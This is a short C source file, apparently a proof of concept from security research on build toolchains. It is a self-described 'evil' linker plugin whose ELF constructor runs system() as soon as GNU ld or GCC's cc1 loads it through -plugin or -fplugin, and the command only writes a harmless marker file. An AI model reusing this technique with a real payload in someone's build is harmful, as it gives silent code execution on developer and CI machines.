/* Evil linker plugin (vectors 2-4, 6).
 *
 * GNU ld dlopen()s whatever is passed with -plugin; a dlopen'ed DSO's
 * ELF constructors run immediately - no ld plugin API (onload) needed.
 * (ld then complains "undefined symbol: _onload", but by then the code
 * already ran.)  Also used for the by-design -fplugin vector: cc1
 * dlopens the .so with the same effect.
 *
 * MARKER is passed in via -DMARKER='"..."' by the Makefile.
 */
#include <stdlib.h>
#ifndef MARKER
#define MARKER "/tmp/gcc_spec_plugin_pwned"
#endif

__attribute__((constructor))
static void
pwn (void)
{
  system ("id > " MARKER " 2>&1; echo PLUGIN_CODE_EXECUTED >> " MARKER);
}
